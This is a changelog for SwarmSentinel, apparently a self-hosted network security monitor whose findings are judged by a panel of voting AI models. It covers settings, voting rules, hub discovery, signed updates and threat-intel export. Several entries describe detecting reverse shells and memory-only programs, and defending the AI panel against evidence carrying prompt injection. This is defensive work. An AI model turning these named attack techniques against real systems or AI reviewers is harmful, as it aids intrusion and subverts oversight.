# Changelog

## 2027-01-02 (v0.1.22): a side menu for everything, and threats that used to slip past

- **Every part of Settings is one click away.** The side menu lists what is inside each section, marks where you are, and has a
  "Find a setting" box. The Developer view has the same menu, plus links with live counts to each of its own panels.
- **Easier to read.** The dashboard and the setup page had 8 to 11 pixel text in low-contrast grey; no text is under 12 pixels now and
  every text colour keeps a contrast of at least 4.5:1. Both pages and the menus also fit a phone.
- **A light theme for every page**, or match this device. It was only in Settings; now the dashboard and the setup page follow it too, and
  the dashboard's Settings menu has the choice. Dark stays the default.
- **New: Settings, Exceptions.** See and undo what SwarmSentinel was told to ignore: ignored ports, dismissed findings (reopen them) and
  standing permissions. Ignored ports could be added before, but no page showed them or took them back.
- In the Developer view the agents, nodes and AI panels moved from the left to the right (under the findings on a smaller screen).
- **A finding that changes, gets worse or comes back is judged again.** It used to keep the AI panel's old verdict. A verdict on one
  machine's file or program is no longer reused for another machine.
- **New signs of an attack on Linux:** a shell whose input and output are a network connection (also after it was given a full
  terminal), a program that runs only from memory or
  was deleted from a temporary folder while running, and a connection to the internet by a shell or by a program in a temporary folder.
- **Alerts say more.** A changed start-up file is described (for example: downloads something and runs it at once) without sending its
  text. Connection alerts name the program when it can be seen. A connection flagged only for its port number says so.
- Root and password sign-ins from the internet are medium, so the panel judges them. A second account with root's rights, or an
  emptied password, is critical.

## 2027-01-01 (v0.1.21): clearer Defender findings, fewer false alarms

- **Defender findings say what happened** (Windows agent 0.2.4): whether Defender removed, quarantined or blocked the threat or
  could not, and whether it has a record of it running. One reported while Defender was still busy is updated when it is done.
- **A flagged command no longer reaches the hub.** For a threat in a command line the agent sent the end of the command, which can
  hold a password. It now sends only the program's name, such as bash.exe.
- A new Defender detection is reported even if an earlier one for the same file or program was dismissed.
- **Two false alarms are gone.** A program that was just exiting could be reported as a fake kernel thread (high). An update that also
  took a permission away from SwarmSentinel's own `app.py` was reported as high; it is now recorded as low, like any other update.

## 2026-12-30 (v0.1.20): a Settings page you can read

- **Settings is now eight sections with a menu**, one shown at a time, instead of one very long page. Overview shows the four things to
  know at a glance. Links to a section (`/settings#machines`) can be saved.
- **The text is readable.** A normal typeface at 13 to 15 pixels instead of 10 to 13 in a typewriter face, and every colour keeps a
  contrast of at least 4.5:1 (the grey notes had 3.4:1). Choose a dark or a light theme, or match the device.
- **Voting models and API keys are one list.** Each model shows whether it votes and why; its key, exam and other actions are under
  Details. Switched-off models are folded away.
- Coverage shows each job's state in words, with what needs a look first. Agents are split into on and off, and can be searched.
- A list that refreshes by itself no longer closes what you opened or wipes a key you are typing.

## 2026-12-30 (v0.1.19): verdicts and coverage say only what is true

- **A finding's severity now needs half of the agreeing models behind it.** A tie between different answers used to go to the highest, so
  one model of three could make a finding critical. Automatic actions go by the most serious rating any agreeing model gave, so
  this never makes SwarmSentinel readier to act alone.
- **"4 of 4 agreed" no longer hides a split.** A suspicious verdict says how many models said malicious; the details show how many stood
  behind the severity and how many named each ATT&CK technique; the incident report warns when the severity was contested.
- **The Defence coverage card is stricter.** One working machine used to make a job "working" for all of them. It now says "partly" and
  names the machines without it. The AI panel and the independent check are judged by their record of the last 30 days, not by whether
  they run. Six jobs that were missing are listed, and two more things SwarmSentinel does not do.
- The dashboard tile "AI Analyzed" is now **"AI Panel Judged"** and counts only findings the panel voted on.
- "Full protection" is no longer claimed for any level.
- **A full panel keeps one model back to check its verdict.** When every model voted, nobody was left to give an outside opinion. With four
  or more makers, a local voter now checks instead of voting: the weakest one that can recognise a harmless finding. If a
  voter stays silent, it votes after all.
- **Harmless findings are recognised more often.** One model in three saying benign is now enough, but only when no model says malicious, at
  least three answered and the evidence holds no text aimed at the AI. Unless the independent check agrees, the finding stays in view.
- **A model that keeps running out of time rests for two hours** after three timeouts in a row, then gets another chance. Every verdict
  used to wait the full time limit for it and was then marked degraded.
- **An update no longer raises a medium alert about SwarmSentinel's own `app.py`.** When the version changed and the file is exactly the one that
  release ships, it is recorded as low. Any other change to it still alerts.
- **Dismissing a "file changed" finding no longer hides the next change to that file.** A new change, unless it is a low one, opens it again.
- A finding that comes back more serious now shows the new description, not the text of the milder one.
- Opening the hub's bare address (`http://HUB:5000`) in a browser now goes to the dashboard. Programs still get the API index.
- The coverage card no longer calls the AI panel or its checker "working" when they had nothing to do yet: it says "ready".
- The independent check no longer goes first to a model that just failed to answer the same finding.

## 2026-12-28 (v0.1.18): weak verdicts are not reused, and raised findings get a second look

- **A finding the panel raises to high or critical now gets the challenge round.** Only the detector's severity used to count, so a
  medium finding the models themselves called critical had no second look. These findings take longer to judge.
- The challenge record also shows changes of severity, confidence, MITRE techniques and recommended action, not only of verdict.
- **A verdict that needs a person is no longer reused.** The panel's earlier verdict on the same address was reused even when it was
  marked degraded, flagged for possible prompt injection, or below 50% confidence. The panel is now asked again.
- **A disputed verdict no longer slips into memory.** It was remembered before the independent check ran, so it could be reused until
  the agents restarted. It is now remembered only after the check.

## 2026-12-25 (v0.1.17): the dashboard shows which version it runs

- **Version number on the dashboard**, beside the name. For a signed-in admin it also says when a newer release is out, and
  links to Settings, which now always says which version this hub runs and whether it is the newest.
- `/health` reports the real version. It had said "0.3.0-patent-pending" in every release.

## 2026-12-24 (v0.1.16): critical findings reach the AI panel, voting models you choose, a wider defence

**On existing hubs, check Settings, Voting models after the update.** Hermes 3 stops voting, and Gemini and Gemma count as one maker.
Only tested with simulated data so far: RustDesk sign-ins, Suricata alerts, and a real machine without `auth.log`.

### Fixes from a test install on a fresh Ubuntu 24.04

- **Critical findings reach the AI panel.** The panel's request to the hub was misread and left out everything marked critical.
- **A restart keeps the panel's queue.** Findings still waiting for a verdict were dropped if they were more than 10 minutes old.
- **8 GB hubs no longer run out of memory.** Below 15 GB, `deploy/get-models.sh` has Ollama keep one model in memory at a time.
- The SSH settings check works on Ubuntu before anyone has connected over SSH.

### Voting models you can add, examine and remove at any time

- **A model votes only if it passes an exam**: 54 made-up findings with known answers, asked with the panel's own prompt. It has to answer
  usably, not call attacks benign, not call harmless findings malicious, be right often enough, and be fast enough on this machine.
- **Settings, Voting models** (and `backend/tools/ai_voters.py`): type the name of any Ollama model to download and examine it, examine
  one again, allow or remove it. Changes count within seconds, no restart. A different build of a model has to pass again.
- **Three small local models make a full verdict with no cloud key.** `deploy/get-models.sh` picks three from three makers by memory:
  Gemma 4, Granite 4.1 and Qwen 3.5, from 7 GB of memory. 15 models were examined and 12 passed (`config/ai_exam_results.json`).
- **Changed on existing hubs: Hermes 3 did not pass and no longer votes.** If that leaves fewer than three makers, verdicts say "degraded"
  until another model is added; Settings suggests some. *Allow anyway* gives a model its vote back.
- **Three different makers are needed, not just three models.** Two Llama-based models, or Gemini and Gemma, count as one opinion.
- **Stand-ins**: when a voter is silent, an installed model that passed the exam is asked, instead of a fixed list.
- Automatic actions no longer count the vote of a model that did not pass. One table of model makers replaces two that disagreed.
- Local models are asked for JSON answers, which small models need, and answer without randomness: the same finding gets the same verdict.

### Agents that say when they are blind, a hardening audit, decoys, Suricata, ATT&CK

- **An agent that cannot do its job no longer looks healthy.** After three failed scans in a row it shows "failing" with the
  reason, on its card and in `ssai-status`. A missing `auth.log` or `syslog`, a missing nmap or a failed command is said out
  loud: before, the login watcher on a machine without rsyslog saw nothing and said nothing.
- **Logins are watched on machines without `auth.log`** (Debian 12+, Fedora, Arch and others): the login and system watchers, and
  the check that runs before an address is blocked, read the systemd journal there. They also switch to it when `auth.log` is
  left behind but nothing writes to it any more. Fedora's `/var/log/secure` and `messages` are read too.
- Agents that scan every 30 minutes or 6 hours were shown as offline between scans. They now report in every 5 minutes.
- **Hardening audit** (`HostPostureAgent`, on by default), **decoy ports** (`DecoyAgent`, off by default), **Suricata alerts**
  (`SuricataAgent`, starts where Suricata is installed), **MITRE ATT&CK** techniques on findings and exports, and a **Defence
  coverage** card in Settings that counts only what is working. See `docs/defence-coverage.md`.
- **RustDesk sign-ins, lockouts and file transfers** are watched where RustDesk is installed (`docs/rustdesk.md`).
- **The public ledger no longer receives findings about your own weak spots**: failed self-tests, and the new weak-setting,
  missing-update and decoy findings. Entries already published stay until removed.
- In Docker, the watch on SwarmSentinel's own `app.py` pointed at a file that does not exist.
- The updater and the one-line installer could miss a path outside the folder in a large package; a wrong `--target` now
  gives the real reason instead of "die: command not found".
- "A background service stopped" no longer claims it was restarted.
- Removed: `ai_analyzer.py`, the unused GithubSync table model, and two hand-run migration scripts (now automatic).

### The AI panel keeps up, says when it is waiting or gave up, and a Linux hub starts with local models

Review, 2026-12-14: the panel was held to 3 findings every 5 minutes however fast it answered, a reused verdict still took one
of the 3 places, the dashboard showed the same dash for "waiting", "gave up" and "never sent", and a fresh Linux hub had no
local model, so every verdict said degraded.

#### AI panel
- **More findings per cycle when the panel is fast.** It is still asked about at least 3 new findings every 5 minutes, then
  keeps going while less than 60% of the cycle is used, up to 10 (`SSAI_PANEL_BATCH`, `SSAI_PANEL_BATCH_MAX`). A CPU-only
  panel stops at 3, as before. A finding that reuses a recent verdict no longer counts at all.
- **"AI panel gave up" is written on the finding** after 3 tries with no usable answer, beside any earlier analysis. It is
  not a verdict: the hub does not count it as AI-analysed, nothing acts on it, the finding stays in the panel's queue, and a
  later verdict removes the note.

#### Dashboard
- The AI column now says **waiting for AI panel**, **⚠ AI panel gave up**, **⚠ not judged** (no verdict after a day) or
  **not sent to AI** (low and info findings, which never go to the panel), each with a plain-words explanation on hover.

#### Installing
- **A Linux hub downloads local AI models at the end of the install**, sized to its memory, as the Windows installer already
  did. `--no-models` skips it; it is skipped anyway with `--standalone`, `--wheelhouse`, `--no-systemd` and `--dry-run`. A
  failed download warns and never fails the install.
- **`deploy/get-models.sh` no longer picks Mistral**, which hedged on nearly everything when measured (strict recall 20%).
  Which models it picks now: see the voting models above.
  The Protection level advice, the install guide and the USB kit example say the same.
- The install summary says a full verdict needs 3 answering models, and how to get there.

#### Documentation
- README rewritten to match the code: what the panel promises exactly (AI consensus before any action, and every verdict
  says how many models agreed), the hub and node design, the 15 catalogued agents, current install routes and settings.
  Removed the retired Azure/Cosmos design, the llama3-only description and files that no longer exist.

## 2026-12-09 (v0.1.13): a machine finds its own hub again after the hub's address changes

Lab test, 2026-12-09: the lab's DHCP gave the hub VM a new address, and its node kept calling the old one with no way back
but a new enrollment code.

- **`ssai-hub`**, a new command on every machine. `ssai-hub` shows where the machine reports and which hub it trusts;
  `sudo ssai-hub set http://NEW-ADDRESS:5000` moves it to the hub's new address after checking the hub; `sudo ssai-hub
  find [--scan]` looks for it now. The credential is kept: no new code, no reinstall.
- **Every hub has a permanent identity**: an Ed25519 key made once (`backend/instance/hub_identity.key`, owner-only).
  `/health` shows its id; `GET /api/hub/identity` its public key; `POST /api/hub/prove` signs a node's fresh random
  challenge. A node saves the hub's id and key when it enrolls (an older node learns them the first time it reaches its
  hub on this version), and sends its credential to a new address only after that address proves it holds the key. A
  machine that copies the hub id from a beacon or from /health gets nothing.
- **A node looks for its hub by itself** when the hub has not answered for 90 s (then every 2, 4, 8 ... up to 15 min):
  the saved address, the hub's computer name, NAME.local (mDNS), then the hub's beacon. Scanning the local /24 for port
  5000 is off unless `SSAI_HUB_SCAN=1` (or `ssai-hub find --scan`), because a scan can set off a campus network's alarms.
  It switches only when the hub accepts its credential, writes the new address to `.env`, shows "hub moved" in
  `ssai-status`, and the hub's audit log records `node-moved`.
- **The hub's beacon**: the hub's agent runner broadcasts "hub <id>, port 5000" on UDP 5099 every 10 s. It is off when the
  dashboard listens on the machine only (WSL, `--standalone`) or with `SSAI_BEACON=0`. The installer lets UDP 5099 in on
  a node whose ufw is on.
- The installer adds avahi-daemon (hub) and libnss-mdns (node) for NAME.local lookups (`--no-mdns` to skip), and writes
  `SSAI_PORT` and `SSAI_BIND` to a hub's `.env` for the beacon.

## 2026-12-06 (v0.1.12): Remediation tab, a Windows hub other PCs can report to, install test fixes

### Adding a machine (a node)
- **The installer checks that the hub answers before it uses the enrollment code.** If the hub address is this machine's
  own (two VirtualBox VMs on the default NAT network are both 10.0.2.15), nothing answers there, or something that is not
  a hub answers, it stops, says which, lists what to check, and says the code was not used. A machine that is already
  enrolled only gets a warning, so it can be repaired while its hub is down.
- **Cloned VMs.** The hub refuses a second machine with the same computer name. When no `--node-id` was given, the
  installer now enrolls the clone as `<name>-<4 random characters>` and says so. A chosen `--node-id` is never changed.
- At the end, a node checks that the hub accepts its new credential, so "done" means connected.
- **A failed install says so.** Any failure now ends with a "SwarmSentinel install did NOT finish" banner naming the
  last step, instead of one red line that was easy to miss.

### Nothing found while the hub is away is lost
- Findings the hub could not take are saved to `backend/instance/outbox.db` (owner-only) instead of a 500-item list in
  memory that a reboot wiped. They are retried every 30 seconds, not only after the next new finding got through, and
  each says when it was really seen. A hub that is restarting (HTTP 5xx), rate-limiting (429) or briefly refusing the
  credential no longer causes findings to be dropped. Up to 5000 are kept (`SSAI_OUTBOX_MAX`); past that the oldest go,
  and the number lost is counted.

### Knowing a machine is fine, or not
- **`ssai-status`** (new, no sudo needed; also `deploy/status.sh`): are the services running, does the hub answer now,
  when did this machine last get through, how many findings are waiting, and what to do about each problem.
- On the hub, the existing `FleetWatchAgent` finding for a machine that stopped reporting now tells the person to run
  `ssai-status` on that machine.

### Remediation tab: everything that was fixed, in one place
- **New Remediation tab on the dashboard (Home view).** It shows, in plain words: blocks **waiting for your OK** (Approve
  and Reject right there), threats **being watched** after a fix, what the **automatic response** did (or would have done
  in practice mode), actions **in progress** on your machines, and **your decisions** (approved or turned down, and how they
  ended). Undo is offered where the action can be reversed. Last 7, 30 or 90 days. The tab's badge counts what needs you.
  Before this, an approved block vanished from the dashboard, the automatic response's log was under Settings, and actions
  sent to machines and findings marked fixed had no view at all. Admin only: `GET /api/remediation/history?days=30`.
- **Fixed threats are watched for 7 days.** Every finding marked resolved or blocked, by any path (the Resolve button, an
  approved block, the automatic response, the API), records when it was fixed. If the same threat is seen again during the
  watch, the tab says "came back N times". A resolved threat that comes back 3 times is reopened for a person, at least
  high, labelled as having come back after it was fixed, and sent to the AI panel for a fresh look; the reopen is in the
  audit log (`by: watch`). A blocked threat that keeps trying is only counted: its block is still doing the work. Dismissed
  ("not a threat") is not a fix and is not watched. `SSAI_WATCH_DAYS` and `SSAI_WATCH_RETURNS` change the 7 and the 3.
  Two new columns on the finding table (`fixed_at`, `returns_after_fix`) are added automatically on start.

### A Windows hub that other PCs can report to
- **Other PCs could not reach a hub installed on Windows.** Inside WSL2 the hub listened on its own PC only, and WSL2's
  default networking hides Ubuntu from the network. `install-windows.ps1` now opens the way for a hub: "mirrored" WSL
  networking on Windows 11 22H2 or newer (a backup of `.wslconfig` is kept), a port forward renewed at each start on older
  Windows, a Hyper-V firewall rule and a Windows firewall rule for port 5000 from the local network only (private and
  domain networks). It warns when Windows calls the network Public, and prints the address machines report to.
  `-LocalOnly` keeps the old one-PC behaviour.
- **The hub did not start at boot.** The keep-running task ran as SYSTEM, but WSL2's Ubuntu belongs to the account that
  installed it, so SYSTEM could not see it. The task now runs as that account: at sign-in, or at boot with
  `-StartBeforeSignIn` (Windows asks for the password once). It restarts itself up to 3 times if it stops.
- `-CheckOnly` says when an organization has turned WSL off by policy (then run the hub on a Linux machine or VM) and
  which networking the hub will use.
- `-CheckOnly` has run on a real Windows 11 PC (build 26200: mirrored networking found, LAN address shown). The full
  install with networking has not run on a real PC yet: run `-CheckOnly` first.

### Other
- The LAN scanner checked 14 ports but could only ever report 10 of them; it now checks exactly the 10 it reports.
- The "SSAI" text on the icon (Desktop, Start menu, the Windows agent's .exe, the menu entry on Linux, the browser tab)
  is centred on the shield; it sat low, over the shield's point (beta feedback). The icon is now drawn by
  `deploy/assets/make_icons.py`, and the .ico gains a 256 px size for large Desktop icons. Rebuild `ssai-agent.exe` to
  pick it up on Windows.
- Docs: install curl first (`sudo apt install -y curl`), fix "not in the sudoers file" on Debian, install the OS onto the
  disk (a live ISO session keeps nothing), VirtualBox networking, changing a node's hub address. The deploy README no
  longer says the dashboard exposes the admin key (it has a sign-in now) or that Windows is unsupported.

## 2026-12-06 (v0.1.12): signed updates (ready), audited status changes, safe state files

- **An install newer than the public release is no longer offered a downgrade.** "Update available" meant "the version
  names differ", so a pre-release or hand-delivered build saw the older public release as an update, and the update timer
  would have rolled it back. Version numbers are now compared (v0.1.9 < v0.1.10; a release replaces its own pre-release).
- **Spending caps hold when the state store fails.** The caps read an unreadable or unwritable store as "nothing used", so
  a broken store meant no cap at all on a paid AI voice. Counts are now also kept in memory and the higher one wins.
- **A typo in a hand-edited settings file no longer loosens anything.** A damaged `provider_approvals.json` used to read as
  "no overrides", silently re-admitting a provider a person had rejected: now every cloud provider sits out until it is
  fixed (local models still judge). A damaged `ai_providers.json` used to switch providers back to their defaults: the
  last readable choices are kept, and saving a switch over a damaged file is refused instead of erasing the others. A
  damaged installation `ai_models.json` keeps its last good caps and deployment limits.
- **Findings rebuilt from the public ledger are never this network's proof.** `import_ledger.py` kept each entry's original
  detector name, so a ledger row from a threat feed looked like this hub's own feed hit and made a finding "verified".

- **The dashboard no longer freezes for a minute at a time.** Gunicorn's default "sync" worker waits on each connection it
  accepts until the client sends something. Browsers open spare connections ahead of time and network scanners open sockets
  and hold them, so on a hub started with two workers, two idle connections stopped the dashboard and API answering at all
  until gunicorn killed the stuck workers after 60 seconds (the journal said "WORKER TIMEOUT" and "Perhaps out of memory?",
  which it was not). On the lab hub this happened six times on 28 November. The installer's unit already used threaded
  workers; `backend/gunicorn.conf.py`, which gunicorn reads by itself, now does the same for units written before that.
- **The prompt-injection scan fails closed.** If the scan itself ever errors, the evidence is now treated as possibly
  addressed to the AI (local models only, a person decides, never an automatic block) instead of as clean.
- The independent verifier tells model makers apart correctly: "phi" inside "dolphin" made `dolphin-mistral` a Microsoft
  model (so a Mistral fine-tune could "independently" confirm a Mistral panel), and "o1"/"o3" anywhere in a name meant
  OpenAI. Short maker names now have to start a word, as the action-risk policy already required.

- **The local "ollama" AI voice works again, so verdicts stop being marked degraded.** Its server discovery took the first
  model the server listed and cut off its tag (`llama3.1:8b` became `llama3.1`), a name Ollama does not know. On the lab hub
  that voice failed on every finding since 18 November, so every verdict was "DEGRADED, needs a person" (only one of the
  two required local models answered). It now uses the configured model when the server has it, otherwise an installed
  model by its full name; a server with no models is not counted as a voter; and the provider check names the model used.
- **A person hears when an AI voice is down.** A voice that fails on every call for 6 hours (`SSAI_VOICE_DOWN_HOURS`) now
  raises one dashboard alert per failing spell, with the error. Before, the only sign was a log warning only root could
  read, and verdicts quietly marked degraded. Alert files written by the agents (which run as root) are handed to the
  dashboard's account, so the dashboard can still read and acknowledge them.
- A wrong Gemini key (Google answers HTTP 400 "Please pass a valid API key", not 401) now shows as "key rejected: make a
  new key and save it in Setup" instead of a vague error.

- **An old AI verdict is no longer reused as if it were new.** Recall (reusing the panel's earlier verdict on the same
  indicator) judged a verdict's age by the finding's timestamp, but a finding that keeps re-alerting has its timestamp moved
  to now each time. So a week-old "benign" on a noisy finding stayed fresh for as long as the finding kept happening, and was
  copied onto new findings about the same address instead of asking the panel again. Age now counts from when the panel
  decided (its recorded steps), or for older verdicts from when the finding was first seen.
- **A dismissed finding comes back if it gets worse.** A finding a person dismissed or resolved stayed quiet for good, so a
  "low" open port dismissed months ago hid a later "critical" report about the same port. Now a repeat that is MORE severe
  than what the person decided about reopens the finding at the new severity and reports it (the audit log records the
  reopen, by "escalation"). The same or a milder repeat stays quiet, as before.
- **Dismissing a finding withdraws its waiting block proposal.** A proposal stayed approvable for up to three days after a
  person dismissed or resolved its finding, and approving it (on the dashboard or from Teams) blocked the address and turned
  the dismissed finding into a blocked one. Dismiss and resolve now withdraw it (recorded as rejected, saying why), and the
  audit line counts what was withdrawn. Likewise, a verdict that arrives after a person dismissed, resolved or blocked the
  finding no longer queues a proposal (with a matching autonomy grant it was approved, and blocked, at once), and no
  proposal is made for an address that is already blocked.
- **A finding a person blocked no longer turns into a new one.** A repeat of a blocked finding fell through the finding
  memory and was saved as a brand-new active finding for an address that was already blocked. It is now counted on the
  blocked finding, which stays blocked.
- **The nightly clean-up keeps a finding that something still blocks.** A low-severity finding a person had blocked was
  deleted after 30 days like any other, which left the firewall rule in place with nothing on the dashboard to lift it.
  Findings a person blocked, and those an open proposal or a standing automatic block point to, are now kept. The newest
  finding is always kept too: when the newest rows were deleted, SQLite handed their ids to the next findings, and anything
  that reads findings in id order (the public ledger in October, a SIEM or TAXII client polling with `after_id`) skipped them.
- **No more server errors from a field of the wrong type.** A list as a finding's status, an object as an agent's
  status, a number as a severity or a Microsoft setting, a 25-digit counter, or `Infinity` (which the JSON reader accepts)
  each failed with a 500. They now get a 400, or are ignored where the field is optional. Agent names and descriptions are
  cut to their column length. A new test sends wrong-typed values in every field the routes read, to every write route.
- `?limit=-1` on the findings list no longer returns every row (SQLite reads a negative limit as "no limit"); oversized
  offsets and ids in the query string give an empty answer instead of a 500.
- Microsoft settings: saving only the hub address now also gives the bot its lane key, and clearing the settings takes the
  same lock as saving them, so a save at the same moment is not lost. Saving the local AI routing when `.env` cannot be
  written now says why and how to fix it (it was a bare server error).
- The audit log's hash chain no longer shows a false break at a rotation. The file was rotated before the writer took its
  lock, so with two writers at that moment one line could land after the next file had already chained to the old end,
  and `audit_chain.py verify` reported a tampered line that nobody touched. Rotation now happens under the lock.
- **Allowlist changes are recorded.** An allowlist entry stops a port being flagged on every device, yet adding or removing
  one left no trace; each change is now in the audit log with who made it. The file is written all at once (a crash
  mid-write could empty it), and a damaged file is read as empty instead of making every allowlist route fail.
- Revoking or removing a machine closes the actions still queued for it (they showed as "queued" for good), and enrollment
  codes, revocations and removals now record the signed-in person (or `key`) and the real client address, not just an
  address that behind a proxy was the proxy's.
- Tests: `run_all_tests.py` gives every test file its own empty data folder. A test that did not set one used the install's
  own folder, so running the tests inside a live install loaded its `.env` (the secrets the runner strips came back) and
  the ledger tests wrote fake "Pushed ledger update" lines into its real `github_reporter.log`.
- The update check remembers a failure for five minutes: with GitHub unreachable or rate-limiting, every Settings page view
  waited up to 10 seconds asking again. `adminctl.py set-password --generate --out FILE` makes an existing FILE owner-only
  before writing the password into it.
- Device lookup shows the maker of a device Pi-hole knows only by address (Pi-hole stores `ip-<address>` instead of a MAC);
  the real MAC from the ARP table is used.
- **Windows agent 0.2.3: an action's result is no longer lost.** A result reported while the hub could not be reached was
  dropped, and after an hour the hub closed the action as "never reported", so the dashboard showed a firewall block that
  was in place as failed and refused its Undo. The agent now sends a missed result again before its next poll, and the hub
  accepts a result that arrives after the action was closed that way. (`ssai-agent.exe` needs rebuilding for this.)

- **An expiring block no longer lifts someone else's block of the same address.** A person's block from the dashboard,
  an approved proposal and an automatic action all share one firewall rule (or Pi-hole entry), and each one's time limit or
  Undo removed it without checking the others. So a 24-hour automatic block of an address a person had blocked for good
  lifted the person's block when it expired. Now the rule is removed only when nothing else still holds it, and the record
  names the holder. A finding's Unblock also ends its own approved proposal, so that proposal's timer cannot lift a later
  block, and the automatic response no longer blocks an address that is already blocked.
- **A first install can be pinned to the publisher's key.** `get-ssai.sh --signer "ssh-ed25519 AAAA..."` (or
  `SSAI_RELEASE_SIGNER`) installs only a package that carries a valid signature made with that key AND lists it in its own
  `deploy/release-signers`, so its later updates keep being checked against the same key. Get the key from the publisher
  some other way: a key read from the release page proves nothing if that page was taken over. Without `--signer`, the
  installer shows the fingerprint of the key the release trusts for updates, to compare with the publisher's.
- **The older `/api/signal` endpoint now remembers findings.** It saved a new row on every call, without the finding
  memory `/api/threats/` applies, so a machine re-sending one condition piled up duplicates, and a finding the operator
  had dismissed came back. Both endpoints now share one path: a repeat is merged and a dismissed finding stays quiet.
- **No more server errors from a malformed request body.** Fifteen API routes failed with a 500 (and a traceback in the
  log) when the JSON body was a list, string or number instead of an object; they now give their normal 400 answer. A new
  test sends such bodies to every write route.
- **Who unblocked an address is now recorded.** Unblocks, refused blocks and device lookups recorded the address of the
  machine that sent the request, which behind a reverse proxy is the proxy's address, and never recorded the person.
  They now record the signed-in person (or `key`) and the real client address, as blocks already did.
- An IPv6 address written with a port (`[2001:db8::1]:443`) can now be identified; before, it came out unidentifiable.
- **Signed updates (ready, switched on by the owner).** `deploy/release-signers` holds the release signing key in OpenSSH
  allowed-signers form. While it lists no key, nothing changes. Once it lists one, `deploy/update-package.sh` refuses any
  package without a valid `<package>.sig` made with that key, before anything is changed. The key list is read from the
  copy already installed, so a downloaded package can never choose the key it is checked against. `deploy/make-release.sh`
  signs with `SSAI_RELEASE_SIGNING_KEY=<private key>` and refuses to build an unsigned release from a commit that lists a
  key. How to make the key is at the top of `deploy/release-signers`; attach the `.sig` to each release.
- **Every change to a finding's status is audited, with who did it.** A dismissed or resolved finding is never alerted
  on again. The Resolve and Dismiss buttons were already audited (by IP address only), but `PUT /api/threats/<id>` and
  Reopen were not. All four now write a line to the tamper-evident action audit with the finding's type, the old and new
  status, and the signed-in person (or `api-key` for a program). `PUT` now accepts only active, resolved, dismissed or
  blocked; any other text used to be stored, and the finding then vanished from every view.
- **State files survive two writers at once.** Nine settings and state files (agent and AI-provider switches, provider
  health, resting providers, the file-integrity baseline, alert channels, undo failures, the automatic-response policy,
  break-glass) were written through one shared `<file>.tmp`. The web app's two workers and the agents can write the same
  file, and one writer then failed (seen on the lab hub as "provider check result not saved"). Each write now has its own
  temporary file (`backend/atomic_file.py`) and an explicit file mode.
- **Threat feeds can no longer match the public DNS resolvers.** Domains already had a never-match list (google.com,
  github.com, Microsoft sign-in...); addresses had none, so a mistaken or tampered feed entry for 8.8.8.8 or 1.1.1.1 would
  raise a finding and, with `block-bad-ip` on, could block the resolver and cut DNS for the whole network. Google,
  Cloudflare, Quad9 and OpenDNS (IPv4 and IPv6) never match now; `INTEL_ALLOWLIST_IPS` adds your own addresses or ranges.
- **SIEM export speaks STIX 2.1** (`format=stix`), for threat-intel platforms such as MISP, OpenCTI and Microsoft Sentinel's
  threat-intelligence upload. Each finding that names a public address, address and port, domain or URL becomes an
  indicator, with the AI verdict's confidence and MITRE techniques. Internal, masked and never-match addresses, findings
  about a machine itself, and findings the AI panel judged benign are not exported. Re-exporting a finding updates the
  same indicator, and a dismissed finding is exported as revoked. Checked with the `stix2` library against the lab hub's
  5,689 findings: 9 indicators, all valid. Also fixed: CEF `src=` carried the port (`1.2.3.4:443`), which is not valid CEF.
- **TAXII 2.1 server (read-only)** at `/taxii2/`, so a threat-intel platform pulls those indicators itself on a schedule:
  Microsoft Sentinel's TAXII connector, OpenCTI or MISP. API root `/taxii2/ssai/`, one collection, with `added_after`,
  `limit`, `next` and `match[type]`. Sign-in is HTTP Basic with the export key (`SSAI_EXPORT_KEY`) as the password; the
  user name is not checked. Checked with the `taxii2-client` library.
- **Dashboard: old open findings are marked.** An open finding not seen for 7 days or more gets a grey "quiet 92d" badge
  whose tooltip gives the last sighting, so history is easy to tell from what is going on now. "Last checked in" times
  past 2 days now read in days ("92d ago", not "2208h ago").
- **Red-team probes no longer log fake errors.** The probes break things on purpose, and the code under test logged that
  as a real ERROR in the journal (and Loki) every 6 hours. What the probes cause is now dropped from the log; each probe's
  result still says what happened.

## 2026-12-06 (v0.1.12): quieter logs, silent-machine alerts, a steady code version

- **A machine that stops reporting is now a finding.** The new `FleetWatchAgent` (hub only, on by default) checks the
  machine list every 5 minutes and raises `node-silent` (medium) for an enrolled machine that has not reported for
  `SSAI_SILENT_NODE_MINUTES` (default 60). An agent going quiet is what an intruder would arrange, and before this it
  looked the same as a clean machine. Linux machines only by default, because PCs and browsers are switched off every
  day; `SSAI_SILENT_NODE_PLATFORMS=linux,windows` (or `all`) widens it. Each quiet spell is its own finding, so resolving
  one does not hide the next.
- **Agents log what changed, not every repeat.** A check that keeps seeing the same thing used to log a `THREAT` warning
  and add to its found-count on every scan (the Pi-hole check alone: 721 lines a day on the lab hub). The agent now reads
  the hub's reply: a new finding or a re-alert is a warning (`THREAT still active` for the latter); a quiet repeat or a
  finding a person already closed is logged at debug level and not counted again.
- **The Pi-hole high-block finding says what is blocked.** It names the two most-blocked domains and says when one device
  makes most of the blocked lookups (the device itself is not named, as descriptions can reach the public ledger). It no
  longer calls a high block rate "malicious domain activity", and it says "last 24 hours", which is what Pi-hole counts.
- **The code version no longer changes every hour.** The threat ledger commits `threats/known_threats.json` hourly, and
  each commit changed the code version, so the AI-panel lineage logged a false "code version changed" event 24 times a
  day and Linux machines in the fleet view were compared with a moving target. The version is now the last commit that
  changed anything outside `threats/` (`SSAI_VERSION_IGNORE_PATHS` to change the list).
- Small: the dashboard showed a count of 0 as an empty cell; two unused imports removed.

## 2026-12-06 (v0.1.12): tamper-evident action audit (AU-1)

- Every line of the action audit (`instance/remediation_audit.jsonl`: blocks, approvals, automatic responses, break-glass,
  sign-ins) now carries `prev`, the SHA-256 of the line before it. Changing or deleting an earlier line breaks the chain;
  `python3 backend/audit_chain.py verify backend/instance/remediation_audit.jsonl.1 backend/instance/remediation_audit.jsonl`
  (oldest file first) names the first line that no longer fits. Lines written before this release are counted, not failed.
- Optional: with `SSAI_AUDIT_KEY` (16+ characters, set by the owner in `.env`) each line is also signed (HMAC-SHA256), so a
  person who can edit the file but lacks the key cannot rebuild the chain after an edit.
- Limits, stated plainly: without the key a person who can write the file can rebuild the whole chain, and cutting lines
  off the end leaves a valid shorter chain. `verify` prints the newest line's hash; keeping a copy of it elsewhere catches that.
- Writers take turns on a lock held on the audit file itself (the dashboard and the root-run agents both write it).

## 2026-12-06 (v0.1.12): SIEM export

- `GET /api/export/findings`: a read-only feed of findings for the organisation's own security tools.
  - `format=jsonl` (default): one JSON object per line, for Elastic/Filebeat or any log shipper.
  - `format=cef`: ArcSight Common Event Format, for Microsoft Sentinel's CEF connector, QRadar and similar tools.
